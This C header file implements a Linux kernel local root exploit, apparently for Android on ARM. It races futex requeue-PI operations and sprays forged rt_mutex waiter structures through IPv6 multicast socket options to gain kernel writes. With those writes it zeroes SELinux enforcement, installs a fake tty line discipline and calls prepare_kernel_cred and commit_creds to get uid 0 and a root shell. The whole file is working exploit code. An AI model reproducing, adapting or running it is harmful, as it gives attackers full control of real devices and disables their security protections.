#ifndef GL_LDISC_H
#define GL_LDISC_H

#include <poll.h>
#include <termios.h>

#include "gl_log.h"
#include "gl_profile.h"

#ifndef TIOCSPTLCK
#define TIOCSPTLCK 0x40045431
#endif
#ifndef TIOCGPTN
#define TIOCGPTN 0x80045430
#endif
#ifndef FUTEX_PRIVATE_FLAG
#define FUTEX_PRIVATE_FLAG 128
#endif
#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif

#define GLD_STAMP_MAX 512u
#define GLD_PRIO_SEED 140u
#define GLD_WAKE_STATE 3u
#define GLD_WRITE_ATTEMPTS 3u
#define GLD_WAIT_MS 20000u

#define GLD_WAITER_SIZE (g_profile.layout.waiter_size ? g_profile.layout.waiter_size : RTW_SIZE)
#define GLD_WAITER_PRIO (g_profile.layout.waiter_prio_off ? g_profile.layout.waiter_prio_off : RTW_PRIO)
#define GLD_WAITER_WAKE (g_profile.layout.waiter_wake_state_off)
#define GLD_MCAST_SIZE (g_profile.layout.mcast_copy_size)
#define GLD_MCAST_WAITER (g_profile.layout.mcast_waiter_off)

static uint32_t gld_f_wait, gld_f_target, gld_f_chain;
static int gld_stamp_sock = -1;
static atomic_int gld_waiter_tid, gld_waiter_ready, gld_waiter_waiting, gld_owner_started;
static atomic_int gld_consumer_go, gld_consumer_done, gld_all_done;
static atomic_int gld_req, gld_ack;
static atomic_int gld_teardown, gld_owner_done;
static atomic_int gld_phase;
static unsigned gld_anchor_slot;

struct gld_timespec32 {
    int32_t tv_sec;
    int32_t tv_nsec;
};

static long gld_futex(uint32_t *uaddr, int op, uint32_t val, const void *timeout,
                      uint32_t *uaddr2) {
    return syscall(__NR_futex, uaddr, op, val, timeout, uaddr2, 0);
}

static gl_word gld_acquire_anchor(void) {
    unsigned slots = g_profile.layout.lock_anchor_stride
                         ? g_profile.layout.lock_anchor_bytes / g_profile.layout.lock_anchor_stride
                         : 0;
    if (gld_anchor_slot >= slots)
        return 0;
    gl_word addr =
        (gl_word)g_profile.addr.lock_anchor_base + gld_anchor_slot * g_profile.layout.lock_anchor_stride;
    gld_anchor_slot++;
    return addr;
}

static void gl_ldisc_fill_page(uint8_t *p, gl_word page_base) {
    gl_word fake_lock = page_base + RECLAIM_LOCK_OFF;
    gl_word fake_waiter = page_base + RECLAIM_WAITER_OFF;

    memset(p, 0, MM_SLAB_SIZE);

    slab_word(p, RECLAIM_LOCK_OFF + RTM_WAITERS, fake_waiter);
    slab_word(p, RECLAIM_LOCK_OFF + RTM_LEFTMOST, fake_waiter);
    slab_word(p, RECLAIM_LOCK_OFF + RTM_OWNER, 1u);

    slab_word(p, RECLAIM_WAITER_OFF + RTW_PARENT_COLOR, 1u);
    slab_word(p, RECLAIM_WAITER_OFF + RTW_RB_LEFT + 4u, fake_waiter + RTW_RB_LEFT + 4u);
    slab_word(p, RECLAIM_WAITER_OFF + RTW_TASK, (gl_word)g_profile.addr.init_task);
    slab_word(p, RECLAIM_WAITER_OFF + RTW_LOCK, fake_lock);
    if (GLD_WAITER_WAKE)
        slab_u32(p, RECLAIM_WAITER_OFF + GLD_WAITER_WAKE, 0u);
    slab_u32(p, RECLAIM_WAITER_OFF + GLD_WAITER_PRIO, GLD_PRIO_SEED);

    slab_u32(p, RECLAIM_FOPS_OFF + g_profile.layout.ldisc_num_off, g_profile.layout.ldisc_slot);
    slab_word(p, RECLAIM_FOPS_OFF + g_profile.layout.ldisc_ioctl_off,
              (gl_word)g_profile.addr.ldisc_call_gadget);

    if (g_profile.layout.task_flags_off)
        slab_u32(p, RECLAIM_TASK_OFF + g_profile.layout.task_flags_off, 0x100u);
    for (unsigned i = 0; i < TSK_PRIO_SEED_WORDS; i++)
        slab_u32(p, RECLAIM_TASK_OFF + g_profile.layout.task_prio_off + i * 4u, TSK_PRIO_SEED_VALUE);
}

static void gld_build_waiter(uint8_t *w, gl_word pc, gl_word target, gl_word lock) {
    memset(w, 0, GLD_WAITER_SIZE);
    slab_word(w, RTW_PARENT_COLOR, pc);
    slab_word(w, RTW_RB_RIGHT, 0);
    slab_word(w, RTW_RB_LEFT, target);
    slab_word(w, RTW_TASK, (gl_word)g_profile.addr.init_task);
    slab_word(w, RTW_LOCK, lock);
    if (GLD_WAITER_WAKE)
        slab_u32(w, GLD_WAITER_WAKE, GLD_WAKE_STATE);
    slab_u32(w, GLD_WAITER_PRIO, GLD_PRIO_SEED);
}

static void gld_build_stamp(uint8_t *stamp, gl_word pc, gl_word target, gl_word lock) {
    uint8_t w[GLD_STAMP_MAX];
    memset(stamp, 0, GLD_MCAST_SIZE);
    gld_build_waiter(w, pc, target, lock);
    memcpy(stamp + GLD_MCAST_WAITER, w, GLD_WAITER_SIZE);
}

static void gld_stamp_selinux(uint8_t *stamp, gl_word lock) {
    gld_build_stamp(stamp, (gl_word)g_profile.addr.write_scratch,
                    (gl_word)g_profile.addr.selinux_enforcing, lock);
}

static void gld_stamp_ldisc(uint8_t *stamp, gl_word lock) {
    gld_build_stamp(stamp, g_fake_fops,
                    (gl_word)g_profile.addr.tty_ldiscs + g_profile.layout.ldisc_slot * GL_WORD, lock);
}

static void gld_build_phase_stamp(uint8_t *stamp, gl_word lock) {
    if (atomic_load(&gld_phase) == 0)
        gld_stamp_selinux(stamp, lock);
    else
        gld_stamp_ldisc(stamp, lock);
}

static unsigned gld_owner_core(void) {
    unsigned c = 0;
    while (c == WAITER_CORE || c == CONSUMER_CORE)
        c++;
    return c;
}

static void *gld_owner_fn(void *unused) {
    (void)unused;
    pin_core(gld_owner_core());
    if (gld_futex(&gld_f_target, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL)) {
        bad("ldisc owner could not take the target lock, errno %d", errno);
        return NULL;
    }
    while (!atomic_load(&gld_waiter_ready))
        usleep(500);
    atomic_store(&gld_owner_started, 1);
    gld_futex(&gld_f_chain, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL);
    while (!atomic_load(&gld_teardown))
        __asm__ volatile("yield" ::: "memory");
    gld_futex(&gld_f_target, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL);
    gld_futex(&gld_f_chain, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL);
    atomic_store(&gld_owner_done, 1);
    return NULL;
}

static void *gld_waiter_fn(void *unused) {
    (void)unused;
    pin_core(WAITER_CORE);
    atomic_store(&gld_waiter_tid, (int)syscall(__NR_gettid));
    if (gld_futex(&gld_f_chain, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL)) {
        bad("ldisc waiter could not take the chain lock, errno %d", errno);
        return NULL;
    }
    atomic_store(&gld_waiter_ready, 1);
    while (!atomic_load(&gld_owner_started))
        usleep(500);

    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    struct gld_timespec32 timeout = {(int32_t)now.tv_sec + 5, (int32_t)now.tv_nsec};
    atomic_store(&gld_waiter_waiting, 1);
    gld_futex(&gld_f_wait, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, &timeout,
              &gld_f_target);

    uint8_t stamp[GLD_STAMP_MAX];
    int served = 0;
    for (;;) {
        while (atomic_load(&gld_req) == served && !atomic_load(&gld_all_done))
            __asm__ volatile("yield" ::: "memory");
        if (atomic_load(&gld_all_done))
            break;
        int want = atomic_load(&gld_req);
        gl_word anchor = gld_acquire_anchor();
        if (!anchor) {
            bad("ldisc exhausted lock anchors");
            break;
        }
        gld_build_phase_stamp(stamp, anchor);
        setsockopt(gld_stamp_sock, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP, stamp, GLD_MCAST_SIZE);
        atomic_store(&gld_consumer_done, 0);
        atomic_store(&gld_consumer_go, 1);
        while (!atomic_load(&gld_consumer_done) && !atomic_load(&gld_all_done))
            __asm__ volatile("yield" ::: "memory");
        served = want;
        atomic_store(&gld_ack, served);
    }

    uint32_t dummy = 0x80000000u | (uint32_t)getpid();
    struct gld_timespec32 expired = {0, 0};
    gld_futex(&dummy, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, &expired, NULL);

    while (!atomic_load(&gld_teardown))
        usleep(500);
    gld_futex(&gld_f_chain, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL);
    while (!atomic_load(&gld_owner_done))
        usleep(500);
    return NULL;
}

static void *gld_consumer_fn(void *unused) {
    (void)unused;
    pin_core(CONSUMER_CORE);
    int tid;
    while (!(tid = atomic_load(&gld_waiter_tid)))
        usleep(500);
    unsigned calls = 0;
    while (!atomic_load(&gld_all_done)) {
        while (!atomic_load(&gld_consumer_go) && !atomic_load(&gld_all_done))
            __asm__ volatile("yield" ::: "memory");
        if (atomic_load(&gld_all_done))
            break;
        int nice = (int)(calls % 19u) + 1;
        set_nice(tid, nice);
        usleep(CONSUMER_DELAY_US);
        atomic_store(&gld_consumer_go, 0);
        atomic_store(&gld_consumer_done, 1);
        calls++;
    }
    while (!atomic_load(&gld_teardown))
        usleep(500);
    return NULL;
}

static int gld_enforce_is_zero(void) {
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    char c = '1';
    ssize_t n = read(fd, &c, 1);
    close(fd);
    return n == 1 && c == '0';
}

static int gld_open_pty(int *master_out, int *slave_out) {
    int master = open("/dev/ptmx", O_RDWR | O_NOCTTY | O_CLOEXEC);
    if (master < 0)
        return 0;
    int unlock = 0;
    unsigned int number = 0;
    if (ioctl(master, TIOCSPTLCK, &unlock) || ioctl(master, TIOCGPTN, &number)) {
        close(master);
        return 0;
    }
    char path[64];
    snprintf(path, sizeof(path), "/dev/pts/%u", number);
    int slave = open(path, O_RDWR | O_NOCTTY | O_CLOEXEC);
    if (slave < 0) {
        close(master);
        return 0;
    }
    *master_out = master;
    *slave_out = slave;
    return 1;
}

static int gld_ldisc_bound(void) {
    int master = -1, slave = -1;
    if (!gld_open_pty(&master, &slave))
        return 0;
    int disc = (int)g_profile.layout.ldisc_slot;
    errno = 0;
    int ret = ioctl(master, TIOCSETD, &disc);
    int ok = ret == 0;
    if (ok) {
        int n_tty = 0;
        ioctl(master, TIOCSETD, &n_tty);
    }
    close(slave);
    close(master);
    return ok;
}

static int gld_kernel_pointer(int value, gl_word *out) {
    gl_word raw = (gl_word)(uint32_t)value;
    if (raw < (gl_word)GL_KPTR_LOW || raw >= (gl_word)GL_KPTR_HIGH || (raw & 3u))
        return 0;
    if (out)
        *out = raw;
    return 1;
}

static int gld_escalate(int release_fd) {
    int master = -1, slave = -1;
    if (!gld_open_pty(&master, &slave)) {
        bad("ldisc escalation cannot open a pty, errno %d", errno);
        return 0;
    }
    int disc = (int)g_profile.layout.ldisc_slot;
    errno = 0;
    if (ioctl(master, TIOCSETD, &disc)) {
        bad("ldisc escalation TIOCSETD(%d) failed, errno %d", disc, errno);
        close(master);
        close(slave);
        return 0;
    }

    errno = 0;
    int prep = ioctl(master, (unsigned long)g_profile.addr.prepare_kernel_cred, 0);
    gl_word cred = 0;
    if (!gld_kernel_pointer(prep, &cred)) {
        bad("prepare_kernel_cred returned 0x%x, not a kernel pointer", (uint32_t)prep);
        close(master);
        close(slave);
        return 0;
    }
    good("prepare_kernel_cred 0x%llx", GL_A(cred));
    errno = 0;
    int c = ioctl(master, (unsigned long)g_profile.addr.commit_creds, (unsigned long)cred);
    if (c != 0 || getuid() != 0 || geteuid() != 0) {
        bad("commit_creds did not take, uid %u euid %u", (unsigned)getuid(), (unsigned)geteuid());
        close(master);
        close(slave);
        return 0;
    }
    good("commit_creds uid 0");
    set_shell_context();

    if (g_profile.addr.zero_word_gadget) {
        gl_word slot_addr = (gl_word)g_profile.addr.tty_ldiscs + g_profile.layout.ldisc_slot * GL_WORD;
        ioctl(master, (unsigned long)g_profile.addr.zero_word_gadget, (unsigned long)slot_addr);
    }
    int n_tty = 0;
    ioctl(master, TIOCSETD, &n_tty);
    close(master);
    close(slave);

    unsigned char go = 1;
    if (release_fd >= 0)
        (void)!write(release_fd, &go, 1);
    return 1;
}

static int gl_finish_root(const struct gl_runtime *runtime, int no_shell, int want_menu);

static int gld_escalate_and_finish(const struct gl_runtime *runtime, int no_shell, int want_menu,
                                   int release_fd) {
    if (!gld_escalate(release_fd))
        return 6;
    if (!prepare_root_listener())
        return 4;
    return gl_finish_root(runtime, no_shell, want_menu);
}

static int gl_ldisc_root(const struct gl_runtime *runtime, int no_shell, int want_menu) {
    if (gld_enforce_is_zero()) {
        info("selinux already permissive, skipping the enforce write");
        atomic_store(&gld_phase, 1);
    }
    if (atomic_load(&gld_phase) == 1 && gld_ldisc_bound()) {
        good("fake ldisc already installed, escalating directly");
        return gld_escalate_and_finish(runtime, no_shell, want_menu, -1);
    }

    gld_stamp_sock = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (gld_stamp_sock < 0) {
        bad("cannot open the stamping socket, errno %d", errno);
        return 2;
    }

    pthread_t w, o, c;
    if (pthread_create(&o, NULL, gld_owner_fn, NULL) ||
        pthread_create(&w, NULL, gld_waiter_fn, NULL) ||
        pthread_create(&c, NULL, gld_consumer_fn, NULL)) {
        bad("cannot start the ldisc race threads, errno %d", errno);
        return 2;
    }
    unsigned spun = 0;
    while ((!atomic_load(&gld_waiter_waiting) || !atomic_load(&gld_owner_started)) &&
           spun++ < 3000)
        usleep(1000);
    if (!atomic_load(&gld_waiter_waiting) || !atomic_load(&gld_owner_started)) {
        bad("ldisc race setup timed out");
        return 2;
    }
    usleep(200000);

    errno = 0;
    gld_futex(&gld_f_wait, FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 1, (void *)(uintptr_t)1,
              &gld_f_target);
    if (errno != EDEADLK)
        bad("cmp_requeue_pi returned errno %d, wanted %d", errno, EDEADLK);

    int req = 0;
    for (int phase = atomic_load(&gld_phase); phase < 2; phase++) {
        atomic_store(&gld_phase, phase);
        int landed = 0;
        for (unsigned attempt = 0; attempt < GLD_WRITE_ATTEMPTS; attempt++) {
            req++;
            atomic_store(&gld_req, req);
            unsigned waited = 0;
            while (atomic_load(&gld_ack) != req && waited < GLD_WAIT_MS) {
                usleep(1000);
                waited++;
            }
            if (atomic_load(&gld_ack) != req) {
                bad("ldisc chain walk timed out on phase %d", phase);
                break;
            }
            landed = phase == 0 ? gld_enforce_is_zero() : gld_ldisc_bound();
            info("phase %d write attempt %u %s", phase, attempt + 1, landed ? "landed" : "missed");
            if (landed)
                break;
            usleep(50000);
        }
        if (!landed) {
            atomic_store(&gld_all_done, 1);
            atomic_store(&gld_teardown, 1);
            bad("phase %d write never landed, reboot and retry", phase);
            return 6;
        }
    }
    good("both writes landed, fake ldisc installed");
    atomic_store(&gld_all_done, 1);

    int pipefd[2];
    if (pipe(pipefd)) {
        bad("ldisc escalation pipe failed, errno %d", errno);
        atomic_store(&gld_teardown, 1);
        return 4;
    }
    pid_t child = fork();
    if (child < 0) {
        bad("cannot fork the escalation child, errno %d", errno);
        atomic_store(&gld_teardown, 1);
        return 4;
    }
    if (child == 0) {
        close(pipefd[0]);
        int rc = gld_escalate_and_finish(runtime, no_shell, want_menu, pipefd[1]);
        _exit(rc);
    }

    close(pipefd[1]);
    unsigned char go = 0;
    unsigned waited = 0;
    for (;;) {
        ssize_t n = read(pipefd[0], &go, 1);
        if (n == 1 || n == 0)
            break;
        if (n < 0 && errno != EINTR && errno != EAGAIN)
            break;
        if (waited++ >= GLD_WAIT_MS)
            break;
        usleep(1000);
    }
    close(pipefd[0]);
    atomic_store(&gld_teardown, 1);

    int status = 0;
    while (waitpid(child, &status, 0) < 0 && errno == EINTR) {
    }
    if (go != 1) {
        bad("escalation child did not confirm root");
        return 6;
    }
    good("root ready via tty-ldisc call gadget");
    return 0;
}

#endif
